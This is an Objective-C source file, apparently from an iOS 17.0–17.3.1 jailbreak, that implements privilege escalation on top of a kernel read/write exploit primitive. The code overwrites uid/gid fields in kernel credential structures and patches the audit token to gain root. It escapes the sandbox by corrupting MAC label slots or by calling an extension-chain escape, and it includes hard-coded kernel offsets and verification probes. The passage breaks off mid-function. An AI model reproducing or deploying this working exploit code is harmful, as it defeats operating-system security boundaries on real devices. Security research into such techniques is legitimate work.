#import "PEBypass.h"
#import "TIDLogger.h"
#import "TIDRecovery.h"
#import "TIDSettings.h"

#import <UIKit/UIDevice.h>
#include <sys/param.h>
#include <stdlib.h>
#include <string.h>
#include <errno.h>
#include <unistd.h>
#include <fcntl.h>

// libproc.h is absent from the bundled iPhoneOS16.5 SDK, but these
// libSystem functions are present at runtime.
#ifndef PROC_ALL_PIDS
#define PROC_ALL_PIDS 1
#endif
int proc_listpids(uint32_t type, uint32_t typeinfo, void *buffer, int buffersize) __attribute__((weak_import));
int proc_pidpath(int pid, void *buffer, uint32_t buffersize) __attribute__((weak_import));
int csops(pid_t pid, unsigned int ops, void *useraddr, size_t usersize) __attribute__((weak_import));

#include "Lara/utils.h"
#include "Lara/darksword.h"
#include "Lara/offsets.h"
#include "Lara/pe/sbx.h"

extern uint64_t VM_MIN_KERNEL_ADDRESS;
extern uint64_t VM_MAX_KERNEL_ADDRESS;

// iOS 17.0 - 17.3.1 has fixed in-kernel offsets. DarkSword's exploit offsets
// are still required to match exactly; user settings only affect the PE writes.
#define TID_EXPECT_PROC_PROC_RO  0x18u
#define TID_EXPECT_PROC_PID      0x60u
#define TID_EXPECT_PROC_FLAG     0x454u
#define TID_EXPECT_PROC_RO_UCRED 0x20u
#define TID_EXPECT_UCRED_LABEL   0x78u

#define TID_UCRED_IDENTITY_START 0x18u
#define TID_UCRED_IDENTITY_END   0x78u
#define TID_PRIMITIVE_SIZE       32u
#define TID_MAX_FIELD_OFFSET     0xFFFu

#define TID_CS_PLATFORM_BINARY 0x04000000
#define TID_CS_OPS_STATUS      0x0

static NSString *const kTIDPEVersion = @"SAFE-PE-v12";

typedef struct {
	uint32_t procProcRO;
	uint32_t procPID;
	uint32_t procFlag;
	uint32_t procROUcred;
	uint32_t ucredLabel;
	uint32_t ucredUID;
	uint32_t ucredRUID;
	uint32_t ucredSVUID;
	uint32_t ucredGroups;
	uint32_t ucredRGID;
	uint32_t ucredSVGID;
	uint32_t labelSlot;
	uint32_t procSVUID;
	uint32_t procSVGID;
	uint32_t taskTokens;
	uint32_t auditToken;
	TIDUcredWriteMode mode;
	uint32_t customStart;
	uint32_t customBytes;
	BOOL dopamineCompat;
	BOOL patchAuditToken;
	TIDSandboxBypassMode sandboxMode;
} TIDPEConfig;

static NSString *TIDHexBytes(const uint8_t *bytes, size_t length)
{
	NSMutableString *result = [NSMutableString stringWithCapacity:length * 2];
	for (size_t i = 0; i < length; i++) {
		[result appendFormat:@"%02x", bytes[i]];
	}
	return result.copy;
}

static void TIDPELog(NSString *format, ...)
{
	va_list arguments;
	va_start(arguments, format);
	NSString *message = [[NSString alloc] initWithFormat:format arguments:arguments];
	va_end(arguments);
	[[TIDLogger sharedLogger] log:[NSString stringWithFormat:@"[pe] %@", message]];
}

static void TIDFlushNow(void);

// Stage markers are also visible in the on-screen log. If the device reboots,
// the last marker the user saw tells us exactly which write caused it.
static double sLastStageSeconds = 0.0;

static void TIDStage(NSString *stage)
{
	double now = TIDLogElapsedSeconds();
	double delta = sLastStageSeconds > 0.0 ? now - sLastStageSeconds : 0.0;
	sLastStageSeconds = now;
	[[TIDLogger sharedLogger] log:[NSString stringWithFormat:@"[stage] %@ (T+%.3fs, +%.3fs from previous stage)",
	                              stage, now, delta]];
	// Persist the marker and upload it BEFORE the following kernel write. A
	// panic inside ds_kwrite* then leaves both the file and the bridge with
	// the exact stage that was about to touch the kernel.
	[[TIDRecovery shared] setStage:stage detail:nil];
	TIDFlushNow();
}

static void TIDFlushNow(void)
{
	[[TIDLogger sharedLogger] flushSync];
}

// Every failure goes through one place: the on-screen line states the exact
// stage and the exact reason, the recovery record stores the same text, and
// the technical log keeps the address/value that caused it.
static BOOL TIDPEFail(NSString *stage, NSString *reason)
{
	TIDPELog(@"ERROR at %@: %@", stage.length ? stage : @"kernel-write", reason);
	if (stage.length) [[TIDRecovery shared] setStage:stage detail:reason];
	else [[TIDRecovery shared] setDetail:reason];
	[[TIDRecovery shared] setError:reason];
	[[TIDLogger sharedLogger] userError:[NSString stringWithFormat:@"PE failed at %@: %@", stage, reason]];
	TIDFlushNow();
	return NO;
}

static bool TIDIsKernelPointer(uint64_t address)
{
	return address > VM_MIN_KERNEL_ADDRESS && address < VM_MAX_KERNEL_ADDRESS;
}

static uint32_t TIDMin32(uint32_t a, uint32_t b)
{
	return a < b ? a : b;
}

static TIDPEConfig TIDLoadConfig(void)
{
	TIDPEConfig config;
	memset(&config, 0, sizeof(config));
	TIDSettings *settings = [TIDSettings shared];

	config.procProcRO    = [settings offsetForKey:TIDSettingProcROOffsetKey default:0x18];
	config.procPID       = [settings offsetForKey:TIDSettingProcPIDOffsetKey default:0x60];
	config.procFlag      = [settings offsetForKey:TIDSettingProcFlagOffsetKey default:0x454];
	config.procROUcred   = [settings offsetForKey:TIDSettingProcROUcredOffsetKey default:0x20];
	config.ucredLabel    = [settings offsetForKey:TIDSettingUcredLabelOffsetKey default:0x78];
	config.ucredUID      = [settings offsetForKey:TIDSettingUcredUIDOffsetKey default:0x18];
	config.ucredRUID     = [settings offsetForKey:TIDSettingUcredRUIDOffsetKey default:0x1C];
	config.ucredSVUID    = [settings offsetForKey:TIDSettingUcredSVUIDOffsetKey default:0x20];
	config.ucredGroups   = [settings offsetForKey:TIDSettingUcredGroupsOffsetKey default:0x28];
	config.ucredRGID     = [settings offsetForKey:TIDSettingUcredRGIDOffsetKey default:0x68];
	config.ucredSVGID    = [settings offsetForKey:TIDSettingUcredSVGIDOffsetKey default:0x6C];
	config.labelSlot     = [settings offsetForKey:TIDSettingLabelSlotOffsetKey default:0x10];
	config.procSVUID     = [settings offsetForKey:TIDSettingProcSVUIDOffsetKey default:0x3C];
	config.procSVGID     = [settings offsetForKey:TIDSettingProcSVGIDOffsetKey default:0x40];
	config.taskTokens    = [settings offsetForKey:TIDSettingTaskTokensOffsetKey default:0x40];
	config.auditToken    = [settings offsetForKey:TIDSettingAuditTokenOffsetKey default:0x08];
	config.mode          = settings.writeMode;
	config.customStart   = settings.customStart;
	config.customBytes   = settings.customBytes;
	config.dopamineCompat = settings.dopamineCompat;
	config.patchAuditToken = settings.patchAuditToken;
	config.sandboxMode = settings.sandboxBypassMode;
	return config;
}

static BOOL TIDValidateConfig(TIDPEConfig config)
{
	uint32_t offsets[] = {
		config.procProcRO, config.procPID, config.procFlag, config.procROUcred,
		config.ucredLabel, config.ucredUID, config.ucredRUID, config.ucredSVUID,
		config.ucredGroups, config.ucredRGID, config.ucredSVGID, config.labelSlot,
		config.procSVUID, config.procSVGID, config.taskTokens, config.auditToken
	};
	for (size_t i = 0; i < sizeof(offsets) / sizeof(offsets[0]); i++) {
		if (offsets[i] > TID_MAX_FIELD_OFFSET) return NO;
	}

	// Every 32-byte primitive write must stay inside the identity portion of
	// struct ucred. +0x00..0x17 holds SMR/refcount fields and +0x78 is the MAC
	// label pointer, so neither may be included in a Windows write.
	uint32_t identityFields[] = {
		config.ucredUID, config.ucredRUID, config.ucredSVUID,
		config.ucredGroups, config.ucredRGID, config.ucredSVGID
	};
	for (size_t i = 0; i < sizeof(identityFields) / sizeof(identityFields[0]); i++) {
		if (identityFields[i] < TID_UCRED_IDENTITY_START ||
		    identityFields[i] + 4 > TID_UCRED_IDENTITY_END) return NO;
	}
	if (config.ucredGroups + 60 + 4 > TID_UCRED_IDENTITY_END) return NO;
	if (config.procSVUID + 4 > TID_MAX_FIELD_OFFSET ||
	    config.procSVGID + 4 > TID_MAX_FIELD_OFFSET) return NO;
	if (config.labelSlot > 0x40) return NO;

	if (config.customStart < TID_UCRED_IDENTITY_START ||
	    config.customStart > TID_UCRED_IDENTITY_END - TID_PRIMITIVE_SIZE) return NO;
	if (config.customBytes < 4 || config.customBytes > TID_PRIMITIVE_SIZE) return NO;
	if (config.customStart + config.customBytes > TID_UCRED_IDENTITY_END) return NO;
	return YES;
}

static NSString *TIDModeName(TIDUcredWriteMode mode)
{
	if (mode == TIDUcredWriteModeBlock32) return @"block32";
	if (mode == TIDUcredWriteModeCustom) return @"custom";
	return @"dopamine";
}

// Lara has no 4-byte write primitive: ds_kwrite32() is a 32-byte read/modify/
// write. This helper builds one complete 32-byte image and zeroes only the
// requested 4-byte fields, preserving everything else (including the MAC label
// and refcount fields) in the same single write.
static BOOL TIDWriteFieldsBlock(uint64_t object, uint32_t base,
                                const uint32_t *relativeOffsets, size_t count,
                                const char *name)
{
	if (!TIDIsKernelPointer(object)) {
		return TIDPEFail(@"", [NSString stringWithFormat:@"invalid object for %s: 0x%llx",
		                      name, (unsigned long long)object]);
	}
	if (base > TID_MAX_FIELD_OFFSET) {
		return TIDPEFail(@"", [NSString stringWithFormat:@"invalid window base for %s: 0x%x", name, base]);
	}

	uint8_t image[TID_PRIMITIVE_SIZE];
	uint8_t before[TID_PRIMITIVE_SIZE];
	uint8_t after[TID_PRIMITIVE_SIZE];
	ds_kread(object + base, image, sizeof(image));
	memcpy(before, image, sizeof(image));

	NSMutableString *fields = [NSMutableString string];
	for (size_t i = 0; i < count; i++) {
		uint32_t relative = relativeOffsets[i];
		if (relative + 4 > TID_PRIMITIVE_SIZE) {
			return TIDPEFail(@"", [NSString stringWithFormat:@"field 0x%x outside window for %s",
			                      relative, name]);
		}
		if (i > 0) [fields appendString:@","];
		[fields appendFormat:@"0x%x", base + relative];
		memset(image + relative, 0, 4);
	}

	TIDPELog(@"block %s at 0x%llx base=0x%x fields=[%@] before=%@", name,
	         (unsigned long long)(object + base), base, fields,
	         TIDHexBytes(before, sizeof(before)));
	ds_kwrite(object + base, image, sizeof(image));

	// Do not abort on a per-field readback mismatch. iOS 17 ucred is
	// SMR/refcount managed and the ICMPv6 primitive can observe a stale object;
	// the getuid()/getgid() checks below are authoritative.
	ds_kread(object + base, after, sizeof(after));
	TIDPELog(@"block %s at 0x%llx before=%@ after=%@", name,
	         (unsigned long long)(object + base),
	         TIDHexBytes(before, sizeof(before)), TIDHexBytes(after, sizeof(after)));
	return YES;
}

static void TIDSortOffsets(uint32_t *values, size_t count)
{
	for (size_t i = 0; i < count; i++) {
		for (size_t j = i + 1; j < count; j++) {
			if (values[j] < values[i]) {
				uint32_t tmp = values[i];
				values[i] = values[j];
				values[j] = tmp;
			}
		}
	}
}

// Split a set of ucred field offsets into 32-byte in-object windows. A window
// never starts before +0x18 and never ends at or after the label at +0x78.
static BOOL TIDWriteFieldWindows(uint64_t ucred, uint32_t *fieldOffsets, size_t count, const char *name)
{
	if (count == 0) return YES;
	TIDSortOffsets(fieldOffsets, count);

	size_t index = 0;
	uint32_t windowNumber = 1;
	while (index < count) {
		uint32_t start = fieldOffsets[index];
		if (start < TID_UCRED_IDENTITY_START) start = TID_UCRED_IDENTITY_START;
		if (start > TID_UCRED_IDENTITY_END - TID_PRIMITIVE_SIZE) {
			start = TID_UCRED_IDENTITY_END - TID_PRIMITIVE_SIZE;
		}

		uint32_t relative[TID_PRIMITIVE_SIZE];
		size_t relativeCount = 0;
		while (index < count && fieldOffsets[index] + 4 <= start + TID_PRIMITIVE_SIZE) {
			if (fieldOffsets[index] < start) {
				return TIDPEFail(@"", [NSString stringWithFormat:@"field 0x%x before %s window",
				                      fieldOffsets[index], name]);
			}
			relative[relativeCount++] = fieldOffsets[index] - start;
			index++;
		}
		if (relativeCount == 0) {
			return TIDPEFail(@"", [NSString stringWithFormat:@"empty %s window", name]);
		}

		NSString *windowName = [NSString stringWithFormat:@"%s.%u", name, windowNumber++];
		if (!TIDWriteFieldsBlock(ucred, start, relative, relativeCount, windowName.UTF8String)) return NO;
	}
	return YES;
}

static BOOL TIDApplyProcCredentialFields(uint64_t proc, TIDPEConfig config)
{
	if (!config.dopamineCompat) {
		TIDPELog(@"proc svuid/svgid writes disabled by settings");
		return YES;
	}
	uint32_t fields[2] = { config.procSVUID, config.procSVGID };
	size_t count = 2;
	TIDSortOffsets(fields, count);
	if (fields[1] + 4 <= fields[0] + TID_PRIMITIVE_SIZE) {
		uint32_t relative[2] = { 0, fields[1] - fields[0] };
		uint32_t base = fields[0];
		return TIDWriteFieldsBlock(proc, base, relative, count, "proc.svuid_svgid");
	}
	uint32_t first = 0;
	uint32_t second = 0;
	if (!TIDWriteFieldsBlock(proc, fields[0], &first, 1, "proc.svuid")) return NO;
	return TIDWriteFieldsBlock(proc, fields[1], &second, 1, "proc.svgid");
}

static BOOL TIDApplyUcredFields(uint64_t ucred, TIDPEConfig config, TIDUcredWriteMode mode)
{
	if (mode == TIDUcredWriteModeCustom) {
		uint32_t start = config.customStart;
		uint32_t end = start + config.customBytes;
		uint8_t image[TID_PRIMITIVE_SIZE];
		uint8_t before[TID_PRIMITIVE_SIZE];
		uint8_t after[TID_PRIMITIVE_SIZE];
		ds_kread(ucred + start, image, sizeof(image));
		memcpy(before, image, sizeof(image));

		uint32_t candidates[] = {
			config.ucredUID, config.ucredRUID, config.ucredSVUID,
			config.ucredGroups, config.ucredGroups + 4, config.ucredGroups + 8,
			config.ucredGroups + 12, config.ucredGroups + 48,
			config.ucredGroups + 52, config.ucredGroups + 56, config.ucredGroups + 60,
			config.ucredRGID, config.ucredSVGID
		};
		NSMutableString *fields = [NSMutableString string];
		for (size_t i = 0; i < sizeof(candidates) / sizeof(candidates[0]); i++) {
			uint32_t offset = candidates[i];
			if (offset < start || offset + 4 > end) continue;
			memset(image + (offset - start), 0, 4);
			if (fields.length) [fields appendString:@","];
			[fields appendFormat:@"0x%x", offset];
		}

		TIDPELog(@"custom ucred window at 0x%llx start=0x%x logicalBytes=%u physicalBytes=%u fields=[%@] before=%@",
		         (unsigned long long)(ucred + start), start, config.customBytes,
		         TID_PRIMITIVE_SIZE, fields, TIDHexBytes(before, sizeof(before)));
		ds_kwrite(ucred + start, image, sizeof(image));
		ds_kread(ucred + start, after, sizeof(after));
		TIDPELog(@"custom ucred window after=%@", TIDHexBytes(after, sizeof(after)));
		return YES;
	}

	if (mode == TIDUcredWriteModeBlock32) {
		static const uint32_t kFirstBase = 0x18;
		uint32_t posix[] = {
			config.ucredUID - kFirstBase,
			config.ucredRUID - kFirstBase,
			config.ucredSVUID - kFirstBase,
			config.ucredGroups - kFirstBase,
			config.ucredGroups + 4 - kFirstBase,
			config.ucredGroups + 8 - kFirstBase,
			config.ucredGroups + 12 - kFirstBase
		};
		static const uint32_t kSecondBase = 0x38;
		uint32_t groups[] = { 0, 4, 8, 12, 16, 20, 24, 28 };
		uint32_t thirdBase = TID_UCRED_IDENTITY_END - TID_PRIMITIVE_SIZE;
		uint32_t gids[] = {
			config.ucredGroups + 48 - thirdBase,
			config.ucredGroups + 52 - thirdBase,
			config.ucredGroups + 56 - thirdBase,
			config.ucredGroups + 60 - thirdBase,
			config.ucredRGID - thirdBase,
			config.ucredSVGID - thirdBase
		};
		TIDStage(@"writing-ucred-block1");
		if (!TIDWriteFieldsBlock(ucred, kFirstBase, posix,
		                         sizeof(posix) / sizeof(posix[0]), "ucred.posix.1")) return NO;
		TIDStage(@"writing-ucred-block2");
		if (!TIDWriteFieldsBlock(ucred, kSecondBase, groups,
		                         sizeof(groups) / sizeof(groups[0]), "ucred.groups.2")) return NO;
		TIDStage(@"writing-ucred-block3");
		return TIDWriteFieldsBlock(ucred, thirdBase, gids,
		                           sizeof(gids) / sizeof(gids[0]), "ucred.gids.3");
	}

	// Dopamine's minimal field set. It writes proc+svuid/svgid separately, then
	// only uid/ruid/svuid/groups[0] and rgid/svgid inside ucred. Fewer fields
	// means fewer overlapping 32-byte RMW windows and less SMR disturbance.
	uint32_t fields[] = {
		config.ucredUID, config.ucredRUID, config.ucredSVUID,
		config.ucredGroups, config.ucredRGID, config.ucredSVGID
	};
	TIDStage(@"writing-ucred-dopamine");
	return TIDWriteFieldWindows(ucred, fields, sizeof(fields) / sizeof(fields[0]), "ucred.dopamine");
}

static BOOL TIDApplyAuditToken(uint64_t procRO, TIDPEConfig config)
{
	if (!config.patchAuditToken) return YES;
	if (!TIDIsKernelPointer(procRO)) {
		return TIDPEFail(@"", [NSString stringWithFormat:@"invalid proc_ro for audit token: 0x%llx",
		                      (unsigned long long)procRO]);
	}
	uint64_t auditToken = procRO + config.taskTokens + config.auditToken;
	uint32_t relativeOffsets[] = { 4, 8, 12, 16 };
	TIDStage(@"writing-audit-token");
	TIDPELog(@"audit token address=0x%llx (proc_ro+0x%x+0x%x)",
	         (unsigned long long)auditToken, config.taskTokens, config.auditToken);
	return TIDWriteFieldsBlock(auditToken, 0, relativeOffsets,
	                           sizeof(relativeOffsets) / sizeof(relativeOffsets[0]),
	                           "audit.token");
}

// If the selected mode did not change getuid(), rerun the exact Dopamine
// sequence against a freshly resolved ucred. The re-read matters because a
// stale SMR object can absorb the first write while proc_ro points at a newer
// credential.
static BOOL TIDFallbackDopamine(uint64_t proc, uint64_t *ucredInOut, TIDPEConfig config)
{
	TIDStage(@"retry-read-proc-ro");
	uint64_t procRO = ds_kreadptr(proc + config.procProcRO);
	if (!TIDIsKernelPointer(procRO)) {
		return TIDPEFail(@"retry-read-proc-ro", [NSString stringWithFormat:
		    @"invalid proc_ro pointer 0x%llx at proc+0x%x",
		    (unsigned long long)procRO, config.procProcRO]);
	}
	uint64_t ucred = ds_kreadptr(procRO + config.procROUcred);
	if (!TIDIsKernelPointer(ucred)) {
		return TIDPEFail(@"retry-read-ucred", [NSString stringWithFormat:
		    @"invalid ucred pointer 0x%llx at proc_ro+0x%x",
		    (unsigned long long)ucred, config.procROUcred]);
	}
	TIDPELog(@"retry ucred 0x%llx (previous 0x%llx)",
	         (unsigned long long)ucred, (unsigned long long)*ucredInOut);
	*ucredInOut = ucred;

	config.dopamineCompat = YES;
	TIDStage(@"retry-proc-svuid");
	if (!TIDApplyProcCredentialFields(proc, config)) return NO;
	TIDStage(@"retry-ucred-dopamine");
	if (!TIDApplyUcredFields(ucred, config, TIDUcredWriteModeDopamine)) return NO;
	if (!TIDApplyAuditToken(procRO, config)) return NO;
	TIDPELog(@"retry state: uid=%d gid=%d", getuid(), getgid());
	return getuid() == 0 && getgid() == 0;
}

static BOOL TIDSandboxProbe(NSString **reasonOut)
{
	const char *probePath = "/var/mobile/.tid_unsandbox_probe";
	errno = 0;
	int fd = open(probePath, O_WRONLY | O_CREAT | O_TRUNC, 0644);
	int probeErrno = errno;
	if (fd >= 0) {
		close(fd);
		unlink(probePath);
	}
	NSString *reason = [NSString stringWithFormat:@"sandbox probe path=%s fd=%d errno=%d (%s): %@",
	                    probePath, fd, probeErrno, strerror(probeErrno), fd >= 0 ? @"writable" : @"not writable"];
	TIDPELog(@"%@", reason);
	if (reasonOut) *reasonOut = reason;
	return fd >= 0;
}

static void TIDWriteSandboxSlot(uint64_t label, uint32_t slotOffset)
{
	uint8_t sandboxImage[TID_PRIMITIVE_SIZE];
	ds_kread(label + slotOffset, sandboxImage, sizeof(sandboxImage));
	memset(sandboxImage, 0xFF, 8);
	ds_kwrite(label + slotOffset, sandboxImage, sizeof(sandboxImage));
	uint64_t sandboxAfter = ds_kread64(label + slotOffset);
	TIDPELog(@"sandbox slot +0x%x after=0x%llx", slotOffset, (unsigned long long)sandboxAfter);
}

static BOOL TIDTrySandboxLabelSlots(uint64_t label, TIDPEConfig config)
{
	NSMutableArray<NSNumber *> *slots = [NSMutableArray array];
	void (^addSlot)(uint32_t) = ^(uint32_t slot) {
		if (slot < 0x8 || slot > 0x70) return;
		NSNumber *n = @(slot);
		if (![slots containsObject:n]) [slots addObject:n];
	};

	switch (config.sandboxMode) {
		case TIDSandboxBypassModeLabelSlot:
			addSlot(config.labelSlot);
			break;
		case TIDSandboxBypassModeLabelSlotBoth:
			addSlot(0x10);
			addSlot(0x8);
			addSlot(config.labelSlot);
			break;
		case TIDSandboxBypassModeExtensionChain:
			break;
		case TIDSandboxBypassModeAuto:
		default:
			addSlot(config.labelSlot);
			addSlot(0x10);
			addSlot(0x8);
			break;
	}

	for (NSNumber *slotNum in slots) {
		uint32_t slot = slotNum.unsignedIntValue;
		TIDStage(@"writing-label-sandbox");
		TIDPELog(@"writing sandbox label slot +0x%x (label=0x%llx)", slot, (unsigned long long)label);
		TIDWriteSandboxSlot(label, slot);
		TIDStage(@"pe-label-cleared");
		NSString *reason = nil;
		if (TIDSandboxProbe(&reason)) {
			TIDPELog(@"sandbox cleared via label slot +0x%x", slot);
			return YES;
		}
		TIDPELog(@"label slot +0x%x did not clear sandbox: %@", slot, reason);
	}
	return NO;
}

static void TIDSbxLogBridge(const char *message)
{
	if (!message) return;
	TIDPELog(@"[sbx] %s", message);
}

static BOOL TIDTrySandboxExtensionChain(uint64_t proc)
{
	TIDStage(@"writing-sandbox-ext-chain");
	TIDPELog(@"trying experimental sbx_escape() extension-chain bypass (proc=0x%llx)", (unsigned long long)proc);
	sbx_setlogcallback(TIDSbxLogBridge);
	int rc = -1;
	@try {
		rc = sbx_escape(proc);
	} @catch (NSException *exception) {
		TIDPELog(@"sbx_escape raised %@: %@", exception.name, exception.reason ?: @"");
	}
	sbx_setlogcallback(NULL);
	TIDPELog(@"sbx_escape() returned %d", rc);
	NSString *reason = nil;
	if (TIDSandboxProbe(&reason)) {
		TIDPELog(@"sandbox cleared via extension chain");
		return YES;
	}
	TIDPELog(@"extension chain did not clear sandbox: %@", reason);
	return NO;
}

BOOL TIDAcquireRootAndUnsandbox(void)
{
	// Never patch on an unsupported firmware: wrong offsets can panic the kernel.
	TIDStage(@"pe-check-version");
	BOOL supportedVersion = SYSTEM_VERSION_GREATER_THAN_OR_EQUAL_TO(@"17.0") &&
	                        !SYSTEM_VERSION_GREATER_THAN_OR_EQUAL_TO(@"17.3.2");
	if (!supportedVersion) {
		return TIDPEFail(@"pe-check-version", [NSString stringWithFormat:@"iOS %@ is outside 17.0 - 17.3.1",
		                                      [UIDevice currentDevice].systemVersion]);
	}

	// The primitive must be fully initialized. A half-initialized DarkSword
	// state makes every "kernel-looking" pointer below untrustworthy.
	TIDStage(@"pe-check-ready");
	uint64_t kernelBase = ds_get_kernel_base();
	BOOL ready = ds_is_ready() && kernelBase != 0 &&
	             kernelBase > VM_MIN_KERNEL_ADDRESS && kernelBase < VM_MAX_KERNEL_ADDRESS;
	if (!ready) {
		return TIDPEFail(@"pe-check-ready", [NSString stringWithFormat:
		    @"DarkSword not ready (ready=%d base=0x%llx valid=0x%llx-0x%llx)",
		    ds_is_ready() ? 1 : 0, (unsigned long long)kernelBase,
		    (unsigned long long)VM_MIN_KERNEL_ADDRESS, (unsigned long long)VM_MAX_KERNEL_ADDRESS]);
	}

	// DarkSword's own offsets must stay exact. A saved Lara override or another
	// firmware must abort before any kernel read/write, never guess an address.
	TIDStage(@"pe-check-offsets");
	BOOL laraOffsetsValid =
	    off_proc_p_proc_ro  == TID_EXPECT_PROC_PROC_RO &&
	    off_proc_p_pid      == TID_EXPECT_PROC_PID &&
	    off_proc_p_flag     == TID_EXPECT_PROC_FLAG &&
	    off_proc_ro_p_ucred == TID_EXPECT_PROC_RO_UCRED &&
	    off_ucred_cr_label  == TID_EXPECT_UCRED_LABEL;
	if (!laraOffsetsValid) {
		return TIDPEFail(@"pe-check-offsets", [NSString stringWithFormat:
		    @"unexpected exploit offsets: proc_ro=0x%x pid=0x%x flag=0x%x ucred=0x%x label=0x%x "
		    @"(expected 0x18/0x60/0x454/0x20/0x78)",
		    off_proc_p_proc_ro, off_proc_p_pid, off_proc_p_flag,
		    off_proc_ro_p_ucred, off_ucred_cr_label]);
	}

	TIDPEConfig config = TIDLoadConfig();
	if (!TIDValidateConfig(config)) {
		return TIDPEFail(@"pe-check-settings", [NSString stringWithFormat:
		    @"invalid user offsets or write window: %@", [TIDSettings shared].logDescription]);
	}

	NSString *sandboxMode = @"auto";
	if (config.sandboxMode == TIDSandboxBypassModeLabelSlot) sandboxMode = @"label-slot";
	if (config.sandboxMode == TIDSandboxBypassModeLabelSlotBoth) sandboxMode = @"label-both";
	if (config.sandboxMode == TIDSandboxBypassModeExtensionChain) sandboxMode = @"ext-chain";
	TIDPELog(@"%@: mode=%@ sandbox=%@ proc svuid/svgid=%d ucred windows=%d start=0x%x bytes=%u auditToken=%d",
	         kTIDPEVersion, TIDModeName(config.mode), sandboxMode, config.dopamineCompat ? 1 : 0,
	         config.mode == TIDUcredWriteModeBlock32 ? 1 : 0,
	         config.customStart, config.customBytes, config.patchAuditToken ? 1 : 0);
	TIDPELog(@"settings: %@", [TIDSettings shared].logDescription);
	TIDPELog(@"speculative reads disabled: no proc-list walk, no SMR guessing, no Lara ucred scan");
	TIDPELog(@"kernel context: base=0x%llx slide=0x%llx valid_range=[0x%llx,0x%llx]",
	         (unsigned long long)kernelBase, (unsigned long long)ds_get_kernel_slide(),
	         (unsigned long long)VM_MIN_KERNEL_ADDRESS, (unsigned long long)VM_MAX_KERNEL_ADDRESS);
	TIDPELog(@"caller context: pid=%d uid=%d gid=%d", getpid(), getuid(), getgid());
	uint32_t codeSigningStatus = 0;
	if (csops && csops(getpid(), TID_CS_OPS_STATUS, &codeSigningStatus, sizeof(codeSigningStatus)) == 0) {
		TIDPELog(@"csops status=0x%x", codeSigningStatus);
	} else {
		TIDPELog(@"csops unavailable (errno=%d)", errno);
	}

	// Send everything collected so far BEFORE the first kernel write. If the
	// device reboots during the patch, the bridge still has the diagnostics.
	TIDFlushNow();

	TIDStage(@"pe-resolve-proc");
	// ds_get_our_proc() is cached by ds_run() and is the only proc pointer we
	// trust. ourproc()/procbypid() walk the process list and dereference every
	// candidate; they are never used here because a bad candidate can panic.
	uint64_t proc = ds_get_our_proc();
	if (!TIDIsKernelPointer(proc)) {
		return TIDPEFail(@"pe-resolve-proc", [NSString stringWithFormat:
		    @"invalid self proc 0x%llx; refusing proc-list fallbacks (pid=%d base=0x%llx)",
		    (unsigned long long)proc, getpid(), (unsigned long long)kernelBase]);
	}
	uint32_t kernelPid = ds_kread32(proc + config.procPID);
	if (kernelPid != (uint32_t)getpid()) {
		return TIDPEFail(@"pe-resolve-proc", [NSString stringWithFormat:
		    @"proc pid mismatch: kernel=%u user=%d proc=0x%llx",
		    kernelPid, getpid(), (unsigned long long)proc]);
	}

	TIDStage(@"pe-read-proc-ro");
	uint64_t procRO = ds_kreadptr(proc + config.procProcRO);
	if (!TIDIsKernelPointer(procRO)) {
		return TIDPEFail(@"pe-read-proc-ro", [NSString stringWithFormat:
		    @"invalid proc_ro pointer 0x%llx at proc+0x%x (valid 0x%llx-0x%llx)",
		    (unsigned long long)procRO, config.procProcRO,
		    (unsigned long long)VM_MIN_KERNEL_ADDRESS, (unsigned long long)VM_MAX_KERNEL_ADDRESS]);
	}

	TIDStage(@"pe-read-ucred");
	uint64_t ucred = ds_kreadptr(procRO + config.procROUcred);
	if (!TIDIsKernelPointer(ucred)) {
		return TIDPEFail(@"pe-read-ucred", [NSString stringWithFormat:
		    @"invalid ucred pointer 0x%llx at proc_ro+0x%x",
		    (unsigned long long)ucred, config.procROUcred]);
	}

	// Strongest guard that this is OUR ucred: both ids must match what the
	// kernel reports to userland before any byte is written.
	int32_t beforeUid = (int32_t)ds_kread32(ucred + config.ucredUID);
	int32_t beforeGid = (int32_t)ds_kread32(ucred + config.ucredRGID);
	int32_t userUid = (int32_t)getuid();
	int32_t userGid = (int32_t)getgid();
	if (beforeUid <= 0 || beforeUid > 65535 || beforeUid != userUid ||
	    beforeGid < 0 || beforeGid > 65535 || beforeGid != userGid) {
		return TIDPEFail(@"pe-read-ucred", [NSString stringWithFormat:
		    @"ucred uid/gid %d/%d do not match getuid()/getgid() %d/%d (ucred=0x%llx)",
		    (int)beforeUid, (int)beforeGid, (int)userUid, (int)userGid,
		    (unsigned long long)ucred]);
	}

	TIDStage(@"pe-read-label");
	uint64_t label = ds_kreadptr(ucred + config.ucredLabel);
	if (!TIDIsKernelPointer(label)) {
		return TIDPEFail(@"pe-read-label", [NSString stringWithFormat:
		    @"invalid MAC label pointer 0x%llx at ucred+0x%x",
		    (unsigned long long)label, config.ucredLabel]);
	}

	TIDStage(@"pe-read-sandbox-slot");
	uint64_t sandboxBefore = ds_kread64(label + config.labelSlot);
	BOOL plausibleSandbox = TIDIsKernelPointer(sandboxBefore) ||
	                        sandboxBefore == 0 || sandboxBefore == (uint64_t)-1;
	if (!plausibleSandbox) {
		return TIDPEFail(@"pe-read-sandbox-slot", [NSString stringWithFormat:
		    @"implausible sandbox slot 0x%llx at label+0x%x",
		    (unsigned long long)sandboxBefore, config.labelSlot]);
	}

	TIDPELog(@"validated: proc=0x%llx proc_ro=0x%llx ucred=0x%llx label=0x%llx uid=%d gid=%d sandboxBefore=0x%llx",
	         (unsigned long long)proc, (unsigned long long)procRO,
	         (unsigned long long)ucred, (unsigned long long)label,
	         (int)beforeUid, (int)beforeGid, (unsigned long long)sandboxBefore);
	TIDPELog(@"settings offsets: proc_ro=0x%x pid=0x%x ucred=0x%x label=0x%x uid=0x%x group=0x%x rgid=0x%x",
	         config.procProcRO, config.procPID, config.procROUcred, config.ucredLabel,
	         config.ucredUID, config.ucredGroups, config.ucredRGID);

	// Last flush immediately before the first kernel write.
	TIDFlushNow();
	TIDStage(@"pe-validated-before-writes");
	TIDPELog(@"kernel-write observer armed; exact write addresses will be recorded");
	TIDInstallKernelWriteObserver();

	TIDStage(@"writing-privilege-fields");
	if (!TIDApplyProcCredentialFields(proc, config)) goto fail;
	if (!TIDApplyUcredFields(ucred, config, config.mode)) goto fail;
	if (!TIDApplyAuditToken(procRO, config)) goto fail;
	TIDStage(@"privilege-fields-written");
	TIDPELog(@"post-write state: uid=%d gid=%d", getuid(), getgid());

	// The recurring uid=501 case means the selected write set was applied to a
	// credential that userland no longer uses. Retry the proven minimal set
	// against a freshly resolved ucred before declaring failure.
	if (getuid() != 0 || getgid() != 0) {
